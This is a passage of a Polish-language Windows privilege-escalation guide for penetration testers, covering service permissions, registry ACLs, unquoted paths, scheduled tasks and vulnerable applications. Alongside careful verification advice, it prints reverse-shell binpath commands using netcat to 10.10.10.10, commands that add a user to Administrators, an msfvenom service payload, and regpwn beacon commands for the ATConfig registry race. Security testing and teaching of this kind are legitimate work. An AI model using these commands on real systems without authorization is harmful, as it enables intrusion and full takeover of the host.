W przypadku istniejącej usługi [`SERVICE_START` pozwala podać argumenty do `StartService`](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-startservicew); jest to odrębne od [`SERVICE_CHANGE_CONFIG`](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights). Zanim uznasz dostęp pozwalający uruchomić usługę za coś więcej niż uprawnienie do sterowania nią, przeanalizuj jej kod lub udokumentowany interfejs. Jeśli usługa używa argumentu wybranego przez wywołującego jako ścieżki do dziennika lub pliku eksportu, zweryfikuj tożsamość usługi, dokładny przepływ danych od argumentu do operacji zapisu, ograniczenia dotyczące ścieżki oraz uprawnienia **utworzonego pliku**. Zapis w chronionym katalogu może prowadzić do eskalacji tylko wtedy, gdy istnieje osobny uprzywilejowany komponent przetwarzający lub ładujący, który przyjmuje ten plik; sam dziennik z prawem zapisu lub uprawnienie do uruchomienia usługi nie wystarcza. Pasywna inwentaryzacja nie powinna uruchamiać usługi ani tworzyć pliku testowego.

W przypadku agenta monitorującego NSClient++ plik `nsclient.ini` z prawem odczytu jest **przesłanką do przeglądu konfiguracji**: może zawierać poświadczenia do interfejsu WWW, natomiast `boot.ini` może przekierowywać konfigurację do innej lokalizacji. Sprawdź rzeczywiste konto usługi, nasłuch interfejsu WEB i zasady dostępu oraz to, czy uwierzytelniona rola może zmieniać ustawienia lub skrypty. Wykonanie z podwyższonymi uprawnieniami wymaga ponadto `CheckExternalScripts` (lub innej włączonej ścieżki wykonania), faktycznego uprawnienia do rejestrowania lub modyfikowania polecenia oraz wyzwalacza, który uruchamia je w kontekście tożsamości usługi. Nasłuch ograniczony do interfejsu loopback nadal może być dostępny dla użytkownika lokalnego, ale sama ścieżka pliku, hasło lub nasłuch nie dowodzą istnienia tych uprawnień. Podczas pasywnej enumeracji sprawdzaj metadane i uprawnienia bez wyświetlania sekretów ani wywoływania web API. Zobacz [układ plików NSClient++](https://nsclient.org/docs/concepts/file-layout/), [wytyczne dotyczące bezpieczeństwa interfejsu WWW i skryptów](https://nsclient.org/docs/setup/securing/) oraz [konfigurację skryptów zewnętrznych](https://nsclient.org/docs/reference/check/CheckExternalScripts/).

W przypadku usługi, której `ImagePath` ma wartość `nssm.exe`, sprawdź rzeczywiste konto, na którym działa usługa, oraz jej wartość `HKLM\SYSTEM\CurrentControlSet\Services\<name>\Parameters\Application`: [NSSM przechowuje tam aplikację potomną](https://git.nssm.cc/nssm/nssm/src/96e7f4484a3dc962482c240909fd52b0e0226a60/registry.h), natomiast `AppDirectory` jest jej skonfigurowanym katalogiem roboczym. Zanim uznasz uprawnienia wrappera za pełny obraz granicy uprawnień usługi, sprawdź plik wykonywalny aplikacji potomnej i listy ACL katalogów nadrzędnych. Lokalny endpoint WCF lub SOAP udostępniany przez tę aplikację jest osobną przesłanką do dalszej analizy: potwierdź, że nasłuch jest dostępny dla użytkownika o niższych uprawnieniach, konkretna operacja przyjmuje jego dane wejściowe, a aplikacja potomna usługi wykonuje niebezpieczną operację z uprawnieniami wyższej tożsamości. Samo konto usługi, adres URL endpointu lub ścieżka z prawem zapisu nie dowodzą eskalacji; podczas pasywnej enumeracji unikaj wywoływania operacji usługi.

W przypadku niestandardowej operacji WCF prześledź przepływ ciągu znaków kontrolowanego przez wywołującego do dowolnego środowiska uruchomieniowego PowerShell. [`Pipeline.Commands.AddScript` dodaje tekst skryptu](https://learn.microsoft.com/en-us/dotnet/api/system.management.automation.runspaces.commandcollection.addscript), a [`Pipeline.Invoke` uruchamia potok](https://learn.microsoft.com/en-us/dotnet/api/system.management.automation.runspaces.pipeline.invoke). [`netTcpBinding` z poświadczeniami transportowymi Windows](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/wcf/transport-of-nettcpbinding) uwierzytelnia klienta, ale uprawnienie do wywołania tej **konkretnej** operacji oraz faktyczną tożsamość środowiska uruchomieniowego trzeba sprawdzić osobno. Ścieżka prowadząca od danych wejściowych wywołującego o niższych uprawnieniach do `AddScript` w kontekście tożsamości usługi o wyższych uprawnieniach stanowi granicę wykonania kodu; sam port nasłuchujący, uwierzytelniony klient lub nieużywana metoda w niepowiązanym zestawie nie są dowodem. Przeanalizuj statycznie wdrożoną usługę, kontrakt oraz ustawienia autoryzacji i impersonacji, nie wywołując endpointu podczas enumeracji.

Wyzwalacze usług pozwalają Windows uruchomić usługę po wystąpieniu określonych warunków (aktywność nazwanego potoku lub endpointu RPC, zdarzenia ETW, dostępność adresu IP, podłączenie urządzenia, odświeżenie GPO itp.). Nawet bez uprawnień SERVICE_START często można uruchomić usługi uprzywilejowane przez aktywowanie ich wyzwalaczy. Techniki enumeracji i aktywacji opisano tutaj:

-
{{#ref}}
service-triggers.md
{{#endref}}

### <span class="translation-source-anchor" id="usługa-kolektora-diagnostycznego-visual-studio"></span><span class="translation-source-anchor" id="visual-studio-diagnostic-collector-service"></span>Usługa zbierania danych diagnostycznych Visual Studio

Instalacje Visual Studio z narzędziami C/C++ mogą zawierać `VSStandardCollectorService150`, usługę diagnostyczną skonfigurowaną do działania jako `LocalSystem`. [CVE-2024-20656](https://www.mdsec.co.uk/2024/01/cve-2024-20656-local-privilege-escalation-in-vsstandardcollectorservice150-service/) wykorzystywała wyścig z użyciem łącza katalogowego i łącza menedżera obiektów do przekierowania resetowania listy DACL usługi. Zademonstrowana eskalacja wymagała również dostępnej ścieżki naprawy pakietu MSI Visual Studio Setup WMI Provider i jej pliku docelowego `C:\ProgramData\Microsoft\VisualStudio\SetupWMI\MofCompiler.exe`. Komponent naprawiono w styczniu 2024 roku.

Na potrzeby pasywnej analizy wstępnej sprawdź konto i ścieżkę pliku binarnego tej konkretnej usługi, ustal, czy istnieje ścieżka do kompilatora Setup WMI, i zweryfikuj stan aktualizacji zainstalowanego komponentu. Sam wpis usługi, wersja produktu Visual Studio lub plik kompilatora nie dowodzą, że host jest podatny. Sprawdzenie nie wymaga uruchamiania usługi ani wykonywania naprawy.

Pobierz listę usług:

```bash
net start
wmic service list brief
sc query
Get-Service
```

### <span class="translation-source-anchor" id="permissions"></span>Uprawnienia

Możesz użyć **sc**, aby uzyskać informacje o usłudze.

```bash
sc qc <service_name>
```

Zaleca się korzystanie z narzędzia **accesschk** firmy _Sysinternals_, aby sprawdzić wymagany poziom uprawnień dla każdej usługi.

```bash
accesschk.exe -ucqv <Service_Name> #Check rights for different groups
```

Zaleca się sprawdzić, czy grupa „Authenticated Users” może modyfikować jakąkolwiek usługę:

```bash
accesschk.exe -uwcqv "Authenticated Users" * /accepteula
accesschk.exe -uwcqv %USERNAME% * /accepteula
accesschk.exe -uwcqv "BUILTIN\Users" * /accepteula 2>nul
accesschk.exe -uwcqv "Todos" * /accepteula ::Spanish version
```

[Możesz pobrać accesschk.exe dla XP stąd](https://github.com/ankh2054/windows-pentest/raw/master/Privelege/accesschk-2003-xp.exe)

### <span class="translation-source-anchor" id="enable-service"></span>Włącz usługę

Jeśli pojawia się ten błąd (na przykład w przypadku SSDPSRV):

_Wystąpił błąd systemowy 1058._\
_Nie można uruchomić usługi, ponieważ jest wyłączona lub nie ma powiązanych z nią włączonych urządzeń._

Możesz ją włączyć za pomocą

```bash
sc config SSDPSRV start= demand
sc config SSDPSRV obj= ".\LocalSystem" password= ""
```

**Pamiętaj, że usługa upnphost wymaga do działania usługi SSDPSRV (w przypadku XP SP1)**

**Innym sposobem obejścia** tego problemu jest uruchomienie:

```
sc.exe config usosvc start= auto
```

### <span class="translation-source-anchor" id="modyfikacja-ścieżki-pliku-binarnego-usługi"></span><span class="translation-source-anchor" id="modify-service-binary-path"></span>**Modyfikacja ścieżki do pliku wykonywalnego usługi**

Jeśli grupa „Authenticated users” ma uprawnienie **SERVICE_ALL_ACCESS** do usługi, można zmienić ścieżkę do jej pliku wykonywalnego. Aby ją zmodyfikować i uruchomić **sc**:

```bash
sc config <Service_Name> binpath= "C:\nc.exe -nv 127.0.0.1 9988 -e C:\WINDOWS\System32\cmd.exe"
sc config <Service_Name> binpath= "net localgroup administrators username /add"
sc config <Service_Name> binpath= "cmd \c C:\Users\nc.exe 10.10.10.10 4444 -e cmd.exe"

sc config SSDPSRV binpath= "C:\Documents and Settings\PEPE\meter443.exe"
```

### <span class="translation-source-anchor" id="restart-service"></span>Uruchom ponownie usługę

```bash
wmic service NAMEOFSERVICE call startservice
net stop [service name] && net start [service name]
```

Uprawnienia można podnieść dzięki różnym rodzajom dostępu:

- **SERVICE_CHANGE_CONFIG**: Umożliwia zmianę konfiguracji pliku wykonywalnego usługi.
- **WRITE_DAC**: Umożliwia zmianę uprawnień, co z kolei pozwala zmieniać konfigurację usługi.
- **WRITE_OWNER**: Pozwala przejąć własność i zmienić uprawnienia.
- **GENERIC_WRITE**: Obejmuje również możliwość zmiany konfiguracji usługi.
- **GENERIC_ALL**: Także obejmuje możliwość zmiany konfiguracji usługi.

Do wykrycia i wykorzystania tej podatności można użyć _exploit/windows/local/service_permissions_.

### <span class="translation-source-anchor" id="słabe-uprawnienia-do-plików-binarnych-usług"></span><span class="translation-source-anchor" id="services-binaries-weak-permissions"></span>Słabe uprawnienia do plików wykonywalnych usług

Jeśli usługa działa jako **`LocalSystem`**, **`LocalService`**, **`NetworkService`** lub uprzywilejowane konto domenowe, ale **użytkownicy z niskimi uprawnieniami mogą modyfikować plik EXE usługi lub folder, w którym się on znajduje**, często można przejąć kontrolę nad usługą przez **podmianę pliku wykonywalnego i ponowne uruchomienie usługi**.

**Sprawdź, czy możesz zmodyfikować plik wykonywany przez usługę** albo czy masz **uprawnienia do zapisu w folderze**, w którym znajduje się ten plik ([**przechwytywanie bibliotek DLL**](dll-hijacking/index.html))**.**\
Listę wszystkich plików wykonywanych przez usługi możesz uzyskać za pomocą **wmic** (nie w system32), a swoje uprawnienia sprawdzić za pomocą **icacls**:

```bash
for /f "tokens=2 delims='='" %a in ('wmic service list full^|find /i "pathname"^|find /i /v "system32"') do @echo %a >> %temp%\perm.txt

for /f eol^=^"^ delims^=^" %a in (%temp%\perm.txt) do cmd.exe /c icacls "%a" 2>nul | findstr "(M) (F) :\"
```

Możesz również użyć **sc** i **icacls**:

```bash
sc qc <service_name>
icacls "C:\path\to\service.exe"

sc query state= all | findstr "SERVICE_NAME:" >> C:\Temp\Servicenames.txt
FOR /F "tokens=2 delims= " %i in (C:\Temp\Servicenames.txt) DO @echo %i >> C:\Temp\services.txt
FOR /F %i in (C:\Temp\services.txt) DO @sc qc %i | findstr "BINARY_PATH_NAME" >> C:\Temp\path.txt
```

Szukaj niebezpiecznych uprawnień ACL przyznanych grupom **`Everyone`**, **`BUILTIN\Users`** lub **`Authenticated Users`**, zwłaszcza uprawnień **`(F)`**, **`(M)`** lub **`(W)`** do pliku wykonywalnego usługi albo katalogu, w którym się znajduje. Praktyczny sposób wykorzystania wygląda następująco:<sup>[[27]](#references)</sup>

1. Potwierdź konto usługi i ścieżkę do pliku wykonywalnego za pomocą `sc qc <service_name>`.
2. Potwierdź, że plik binarny można modyfikować, za pomocą `icacls <path>`.
3. Zastąp plik binarny usługi payloadem lub poprawnym, złośliwym plikiem binarnym usługi.
4. Uruchom usługę ponownie za pomocą `sc stop <service_name> && sc start <service_name>` (albo poczekaj na ponowne uruchomienie systemu lub zdarzenie wyzwalające uruchomienie usługi).

Przydatne automatyczne kontrole:<sup>[[28]](#references)</sup>

```powershell
. .\PowerUp.ps1
Get-ModifiableServiceFile -Verbose

SharpUp.exe audit ModifiableServiceBinaries
. .\PrivescCheck.ps1
Invoke-PrivescCheck -Extended -Audit
```

> Jeśli usługa nie pozwala zwykłemu użytkownikowi jej ponownie uruchomić, sprawdź, czy uruchamia się automatycznie podczas startu systemu, czy ma skonfigurowaną akcję uruchamiającą ją ponownie po awarii albo czy może zostać wyzwolona pośrednio przez korzystającą z niej aplikację.

### <span class="translation-source-anchor" id="uprawnienia-do-modyfikacji-rejestru-usług"></span><span class="translation-source-anchor" id="services-registry-modify-permissions"></span>Uprawnienia do modyfikowania rejestru usług

Sprawdź, czy możesz zmodyfikować wpis rejestru którejkolwiek usługi.\
Możesz **sprawdzić** swoje **uprawnienia** do wpisu **rejestru** usługi w następujący sposób:

```bash
reg query hklm\System\CurrentControlSet\Services /s /v imagepath #Get the binary paths of the services

#Try to write every service with its current content (to check if you have write permissions)
for /f %a in ('reg query hklm\system\currentcontrolset\services') do del %temp%\reg.hiv 2>nul & reg save %a %temp%\reg.hiv 2>nul && reg restore %a %temp%\reg.hiv 2>nul && echo You can modify %a

get-acl HKLM:\System\CurrentControlSet\services\* | Format-List * | findstr /i "<Username> Users Path Everyone"
```

Pierwotny test uprawnień sformułowano następująco:

Należy sprawdzić, czy **Authenticated Users** lub **NT AUTHORITY\INTERACTIVE** mają uprawnienia `FullControl`. Jeśli tak, można zmienić plik binarny uruchamiany przez usługę.

Sprawdź, czy **Authenticated Users** lub **NT AUTHORITY\INTERACTIVE** mają uprawnienia umożliwiające zapis w kluczu rejestru danej usługi. Sam wpis na liście ACL nie dowodzi, że dostęp jest faktycznie możliwy: znaczenie mają wpisy odmawiające dostępu, bieżący token oraz uprawnienia dziedziczone. Uprawnienia do klucza rejestru są odrębne od uprawnień `SERVICE_CHANGE_CONFIG` i `SERVICE_START` do obiektu usługi. Eskalacja uprawnień wymaga również pola konfiguracji usługi, które można wykorzystać, sposobu uruchomienia usługi oraz tożsamości usługi o wyższych uprawnieniach. Zobacz dokumentację Microsoft dotyczącą [uprawnień do kluczy rejestru](https://learn.microsoft.com/en-us/windows/win32/sysinfo/registry-key-security-and-access-rights) oraz [uprawnień dostępu do usług](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights).

Aby zmienić ścieżkę pliku binarnego uruchamianego przez usługę:

```bash
reg add HKLM\SYSTEM\CurrentControlSet\services\<service_name> /v ImagePath /t REG_EXPAND_SZ /d C:\path\new\binary /f
```

### <span class="translation-source-anchor" id="wyścig-z-dowiązaniem-symbolicznym-w-rejestrze-umożliwiający-zapis-dowolnej-wartości-hklm-atconfig"></span><span class="translation-source-anchor" id="registry-symlink-race-to-arbitrary-hklm-value-write-atconfig"></span>Wyścig z dowiązaniem symbolicznym rejestru umożliwiający zapis dowolnej wartości w HKLM (ATConfig)

Niektóre funkcje ułatwień dostępu systemu Windows tworzą klucze **ATConfig** dla poszczególnych użytkowników, które proces działający jako **SYSTEM** kopiuje później do klucza sesji w HKLM. **Wyścig z dowiązaniem symbolicznym** rejestru może przekierować ten uprzywilejowany zapis do **dowolnej ścieżki w HKLM**, umożliwiając **zapis wartości** w dowolnym miejscu w HKLM.<sup>[[18]](#references)</sup>

Lokalizacje kluczy (przykład: Klawiatura ekranowa `osk`):

- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\ATs` zawiera listę zainstalowanych funkcji ułatwień dostępu.
- `HKCU\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\ATConfig\<feature>` przechowuje konfigurację kontrolowaną przez użytkownika.
- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\Session<session id>\ATConfig\<feature>` jest tworzony podczas logowania lub przejścia na bezpieczny pulpit i użytkownik może w nim zapisywać.

Przebieg ataku (CVE-2026-24291 / ATConfig):

1. Ustaw w **HKCU ATConfig** wartość, którą ma zapisać proces działający jako SYSTEM.
2. Wywołaj kopiowanie konfiguracji na bezpieczny pulpit (np. przez **LockWorkstation**), które uruchamia przepływ brokera AT.
3. **Wygraj wyścig**, zakładając **oplock** na `C:\Program Files\Common Files\microsoft shared\ink\fsdefinitions\oskmenu.xml`; gdy oplock zostanie wyzwolony, zastąp klucz **HKLM Session ATConfig** **dowiązaniem symbolicznym rejestru** prowadzącym do chronionego celu w HKLM.
4. Proces działający jako SYSTEM zapisuje wartość wybraną przez atakującego pod przekierowaną ścieżką w HKLM.

Gdy możesz już zapisywać dowolne wartości w HKLM, wykorzystaj tę możliwość do eskalacji uprawnień (LPE), nadpisując wartości konfiguracyjne usługi:

- `HKLM\SYSTEM\CurrentControlSet\Services\<svc>\ImagePath` (plik EXE/wiersz poleceń)
- `HKLM\SYSTEM\CurrentControlSet\Services\<svc>\Parameters\ServiceDll` (biblioteka DLL)

Wybierz usługę, którą może uruchomić zwykły użytkownik (np. **`msiserver`**), i uruchom ją po dokonaniu zapisu. **Uwaga:** publicznie dostępna implementacja exploita **blokuje stację roboczą** w ramach tego wyścigu.

Przykładowe narzędzia (RegPwn BOF / wersja samodzielna):<sup>[[19]](#references)</sup>

```bash
beacon> regpwn C:\payload.exe SYSTEM\CurrentControlSet\Services\msiserver ImagePath
beacon> regpwn C:\evil.dll SYSTEM\CurrentControlSet\Services\SomeService\Parameters ServiceDll
net start msiserver
```

### <span class="translation-source-anchor" id="uprawnienia-appenddataaddsubdirectory-w-rejestrze-usług"></span><span class="translation-source-anchor" id="services-registry-appenddataaddsubdirectory-permissions"></span>Uprawnienia AppendData/AddSubdirectory do klucza rejestru usługi

Jeśli masz te uprawnienia do klucza rejestru, oznacza to, że **możesz tworzyć w nim podklucze**. W przypadku usług Windows **wystarczy to do wykonania dowolnego kodu:**

{{#ref}}
appenddata-addsubdirectory-permission-over-service-registry.md
{{#endref}}

### <span class="translation-source-anchor" id="unquoted-service-paths"></span>Ścieżki usług bez cudzysłowów

Jeśli ścieżka do pliku wykonywalnego nie jest ujęta w cudzysłowy, Windows spróbuje wykonać każdy fragment ścieżki kończący się przed spacją.

Na przykład w przypadku ścieżki _C:\Program Files\Some Folder\Service.exe_ Windows spróbuje wykonać:

```bash
C:\Program.exe
C:\Program Files\Some.exe
C:\Program Files\Some Folder\Service.exe
```

Wyświetl wszystkie nieujęte w cudzysłów ścieżki do usług, z wyłączeniem ścieżek należących do wbudowanych usług Windows:

```bash
wmic service get name,pathname,displayname,startmode | findstr /i auto | findstr /i /v "C:\Windows" | findstr /i /v '\"'
wmic service get name,displayname,pathname,startmode | findstr /i /v "C:\Windows\system32" | findstr /i /v '\"'  # Not only auto services

# Using PowerUp.ps1
Get-ServiceUnquoted -Verbose
```

```bash
for /f "tokens=2" %%n in ('sc query state^= all^| findstr SERVICE_NAME') do (
	for /f "delims=: tokens=1*" %%r in ('sc qc "%%~n" ^| findstr BINARY_PATH_NAME ^| findstr /i /v /l /c:"c:\windows\system32" ^| findstr /v /c:"\""') do (
		echo %%~s | findstr /r /c:"[a-Z][ ][a-Z]" >nul 2>&1 && (echo %%n && echo %%~s && icacls %%s | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%") && echo.
	)
)
```

```bash
gwmi -class Win32_Service -Property Name, DisplayName, PathName, StartMode | Where {$_.StartMode -eq "Auto" -and $_.PathName -notlike "C:\Windows*" -and $_.PathName -notlike '"*'} | select PathName,DisplayName,Name
```

**Możesz wykryć i wykorzystać** tę podatność za pomocą metasploit: `exploit/windows/local/trusted\_service\_path` Możesz ręcznie utworzyć plik binarny usługi za pomocą metasploit:

```bash
msfvenom -p windows/exec CMD="net localgroup administrators username /add" -f exe-service -o service.exe
```

### <span class="translation-source-anchor" id="działania-odzyskiwania"></span><span class="translation-source-anchor" id="recovery-actions"></span>Działania naprawcze

Windows pozwala użytkownikom określić działania podejmowane w razie awarii usługi. Tę funkcję można skonfigurować tak, aby wskazywała plik wykonywalny. Jeśli ten plik można podmienić, możliwa może być eskalacja uprawnień. Więcej szczegółów można znaleźć w [oficjalnej dokumentacji](<https://docs.microsoft.com/en-us/previous-versions/windows/it-pro/windows-server-2008-R2-and-2008/cc753662(v=ws.11)?redirectedfrom=MSDN>).

## <span class="translation-source-anchor" id="skrypty-wskazywane-przez-zaplanowane-zadania"></span><span class="translation-source-anchor" id="scheduled-task-script-targets"></span>Skrypty uruchamiane przez zaplanowane zadania

W przypadku włączonego zadania, które uruchamia `cmd.exe /c` z plikiem `.bat` lub `.cmd`, sprawdź skrypt wskazany w **argumentach akcji**, a także `cmd.exe`. To samo dotyczy argumentu jawnie wskazującego plik dla interpretera, takiego jak PowerShell `-File`. Jeśli zaplanowany plik wsadowy zawiera dosłowne wywołanie PowerShell `-File`, sprawdź również ACL wskazanego skryptu; zmienne, instrukcje warunkowe i łączenie poleceń powłoki wymagają ręcznego prześledzenia. Skrypt lub katalog nadrzędny, do którego wywołujący ma prawo zapisu, stanowi potencjalną drogę do wykonania kodu na innym koncie tylko wtedy, gdy skonfigurowana tożsamość zadania różni się od konta wywołującego i zadanie rzeczywiście dociera do tej akcji. ACL zezwalająca wyłącznie na dopisywanie może mieć znaczenie w przypadku skryptów, ale wcześniejsze `exit` lub inny przepływ sterowania mogą sprawić, że dopisane wiersze nie zostaną wykonane. Przed stwierdzeniem, że możliwa jest eskalacja, potwierdź efektywne ACL, [kontekst wykonania zadania](https://learn.microsoft.com/en-us/windows/win32/taskschd/security-contexts-for-running-tasks), katalog roboczy, wyzwalacz i zasady kontroli aplikacji. Podczas inwentaryzacji nie należy modyfikować skryptu ani uruchamiać zadania.

## <span class="translation-source-anchor" id="named-streams-on-accessible-files"></span>Nazwane strumienie w dostępnych plikach

W systemie NTFS plik, który można odczytać, może mieć nazwany strumień `:$DATA`, którego zawartość nie pojawia się na zwykłej liście plików w katalogu. W przypadku niewielkiego, istotnego zbioru dostępnych kopii zapasowych lub plików konfiguracyjnych sprawdź **nazwy i rozmiary** strumieni, zanim otworzysz ich zawartość; Windows udostępnia je przez [`FindFirstStreamW` / `FindNextStreamW`](https://learn.microsoft.com/en-us/windows/win32/fileio/file-streams), a PowerShell przez [`Get-Item -Stream *`](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.management/get-item). Nazwa strumienia sugerująca sekret jest jedynie wskazówką. Sprawdź efektywne uprawnienia do odczytu pliku, obsługę strumieni przez system plików, to, czy strumień zawiera dane uwierzytelniające, których można użyć, oraz konto, na którym faktycznie umożliwiają one uwierzytelnienie. Podczas rutynowej inwentaryzacji unikaj rekurencyjnego skanowania strumieni i wyświetlania ich zawartości.

## <span class="translation-source-anchor" id="pliki-wejściowe-pomocnika-windows-driver-kit-uruchamianego-przez-zaplanowane-zadanie"></span><span class="translation-source-anchor" id="scheduled-windows-driver-kit-helper-inputs"></span>Pliki wejściowe pomocniczego narzędzia Windows Driver Kit uruchamianego przez zaplanowane zadanie

Opcjonalny Windows Driver Kit zawiera `StandaloneRunner.exe`, które może korzystać z `command.txt`, `reboot.rsf` oraz pliku projektu `working\rsf.rsf` ze swojego katalogu roboczego. Zaplanowane zadanie lub usługa uruchamiająca to narzędzie na koncie z wysokimi uprawnieniami może sprawić, że możliwość zapisu do tych plików wejściowych przez użytkownika z niskimi uprawnieniami pozwoli na wykonanie poleceń w kontekście tego konta, nawet jeśli sam plik wykonywalny narzędzia jest chroniony. Potwierdź istnienie procesu korzystającego z tych plików i działającego z wysokimi uprawnieniami oraz możliwość utworzenia lub zmodyfikowania **obu** plików towarzyszących; samo znalezienie narzędzia nie wystarczy.

W przypadku zaplanowanego zadania sprawdź jego [`WorkingDirectory`](https://learn.microsoft.com/en-us/windows/win32/taskschd/execaction-workingdirectory) oraz ACL obu ścieżek do plików towarzyszących. Jeśli zadanie nie określa katalogu roboczego, katalog pliku wykonywalnego jest jedynie wskazówką wymagającą weryfikacji, a nie dowodem na to, skąd zadanie odczytuje pliki wejściowe. Musi być również spełniony warunek dotyczący pliku roboczego projektu. Sprawdź faktyczną tożsamość zadania, zamiast zakładać, że działa jako SYSTEM.

## <span class="translation-source-anchor" id="applications"></span>Aplikacje

### <span class="translation-source-anchor" id="installed-applications"></span>Zainstalowane aplikacje

Sprawdź **uprawnienia do plików wykonywalnych** (być może możesz nadpisać jeden z nich i eskalować uprawnienia) oraz do **folderów** ([przejęcie ładowania bibliotek DLL](dll-hijacking/index.html)).

```bash
dir /a "C:\Program Files"
dir /a "C:\Program Files (x86)"
reg query HKEY_LOCAL_MACHINE\SOFTWARE

Get-ChildItem 'C:\Program Files', 'C:\Program Files (x86)' | ft Parent,Name,LastWriteTime
Get-ChildItem -path Registry::HKEY_LOCAL_MACHINE\SOFTWARE | ft Name
```

#### <span class="translation-source-anchor" id="ścieżka-naprawy-agenta-checkmk-w-windows"></span><span class="translation-source-anchor" id="checkmk-windows-agent-repair-path"></span>Ścieżka naprawy agenta Checkmk dla systemu Windows

[CVE-2024-0670](https://checkmk.com/werk/16361) dotyczyła starszych agentów Checkmk dla systemu Windows, które zapisywały pliki poleceń w `C:\Windows\Temp`, a następnie wykonywały istniejący wcześniej plik zabezpieczony przed zapisem, gdy jego zastąpienie się nie powiodło. Producent usunął problem w wersjach 2.1.0p40, 2.2.0p23, 2.3.0b1 i 2.4.0b1. Sprawdź pełny poziom zainstalowanych poprawek oraz to, czy operacja agenta, której dotyczy problem, może zostać uruchomiona; oznaczenie wskazujące jedynie gałąź, takie jak `2.1`, nie wystarcza do stwierdzenia podatności. Podczas rozpoznania można sprawdzić wersję, stan usługi i uprawnienia do katalogu Temp bez tworzenia plików ani wywoływania poleceń agenta.

#### <span class="translation-source-anchor" id="adselfservice-plus-saml-service-review"></span>Przegląd usługi SAML w ADSelfService Plus

[CVE-2022-47966](https://www.manageengine.com/security/advisory/CVE/cve-2022-47966.html) dotyczyła ADSelfService Plus w kompilacji 6210 i wcześniejszych; producent usunął ją w kompilacji 6211. Ma ona znaczenie tylko wtedy, gdy SAML SSO **jest lub było** włączone. Wpis zainstalowanego produktu lub ścieżka usługi jest więc wskazówką, a nie potwierdzeniem podatności: sprawdź dokładną kompilację, historię konfiguracji SAML, dostępność usługi przez sieć oraz konto, na którym działa. Kod wykonany za pośrednictwem usługi działa z uprawnieniami tego konta; wykonanie z uprawnieniami SYSTEM wymaga instancji działającej jako SYSTEM. Możliwy do odczytania plik `OfflineBackup_*.ezip` w katalogu Backup produktu jest osobną wskazówką dotyczącą zaszyfrowanej kopii zapasowej, a nie dowodem na istnienie danych uwierzytelniających, z których można skorzystać, ani na występowanie tej luki SAML. Podczas rutynowego rozpoznania zapisz jego ścieżkę i prawa dostępu bez rozpakowywania go.

#### <span class="translation-source-anchor" id="granice-uprawnień-kontrolera-jenkins-i-kont-domenowych"></span><span class="translation-source-anchor" id="jenkins-controller-and-domain-account-boundaries"></span>Kontroler Jenkins i granice uprawnień kont domenowych

Na kontrolerze Jenkins działającym w systemie Windows odróżniaj uprawnienie do utworzenia lub skonfigurowania zadania od uprawnienia do jego uruchomienia: [Jenkins opisuje je jako odrębne uprawnienia `Job/Create`, `Job/Configure` i `Job/Build`](https://www.jenkins.io/doc/book/security/access-control/permissions/). Skonfigurowany harmonogram lub zdalny wyzwalacz może zapewniać inną drogę uruchomienia kompilacji, ale sprawdź, czy jest włączony i czy kompilacja rzeczywiście się wykonuje. Kod wykonuje się z tożsamością kontrolera lub wybranego agenta, a zapisanych danych uwierzytelniających można użyć tylko wtedy, gdy zadanie ma dostęp do ich zakresu. Osobno sprawdź dostęp do metadanych `JENKINS_HOME`: Jenkins przechowuje dane uwierzytelniające i klucze szyfrowania w `credentials.xml`, `secrets/hudson.util.Secret` i `secrets/master.key` ([przechowywanie sekretów w Jenkins](https://www.jenkins.io/doc/developer/security/secrets/)). Sama ich obecność nie ujawnia hasła; sprawdź **dostęp do odczytu wymaganych plików** oraz odrębną możliwość ponownego wykorzystania konta, nie wypisując sekretów we współdzielonych wynikach. Jeśli to konto ma uprawnienie zapisu `scriptPath` do obiektu użytkownika w AD, przed uznaniem tego za możliwość wykonania kodu jako inny użytkownik potwierdź istnienie zapisywalnej ścieżki skryptu oraz rzeczywistego procesu logowania lub zaplanowanego procesu uruchamianego jako użytkownik docelowy, który korzysta z tego skryptu. Dalsza kontrola nad grupami wymaga osobnego potwierdzenia efektywnych uprawnień w AD.

#### <span class="translation-source-anchor" id="azure-pipelines-self-hosted-agent-identity"></span>Tożsamość samodzielnie hostowanego agenta Azure Pipelines

W projekcie Azure DevOps Server lub Azure Pipelines odróżniaj uprawnienie do **tworzenia lub edytowania** pipeline’u od uprawnienia do **kolejkowania** go i korzystania z wybranej puli agentów; [Microsoft opisuje uprawnienia pipeline’ów](https://learn.microsoft.com/en-us/azure/devops/pipelines/policies/permissions?view=azure-devops) i [autoryzację puli](https://learn.microsoft.com/en-us/azure/devops/pipelines/agents/pools-queues?view=azure-devops) niezależnie od siebie. Jeśli konto o niższych uprawnieniach może przesłać krok skryptowy i uruchomić ten pipeline na samodzielnie hostowanym agencie Windows, krok wykona się jako [konto systemu operacyjnego skonfigurowane dla agenta](https://learn.microsoft.com/azure/devops/pipelines/agents/agents). Zanim stwierdzisz możliwość przejścia do kontekstu innego użytkownika lub SYSTEM, sprawdź dokładny pipeline, ograniczenia dotyczące gałęzi i zasobów, autoryzowaną pulę, zadanie możliwe do uruchomienia oraz tożsamość usługi agenta. Sama obecność zainstalowanego agenta, rola w projekcie lub uprawnienie do zapisu w repozytorium to tylko wskazówka; podczas pasywnego rozpoznania przejrzyj uprawnienia i lokalne metadane usługi bez uruchamiania kompilacji.

#### <span class="translation-source-anchor" id="poświadczenia-microsoft-entra-connect-sync"></span><span class="translation-source-anchor" id="microsoft-entra-connect-sync-credentials"></span>Dane uwierzytelniające Microsoft Entra Connect Sync

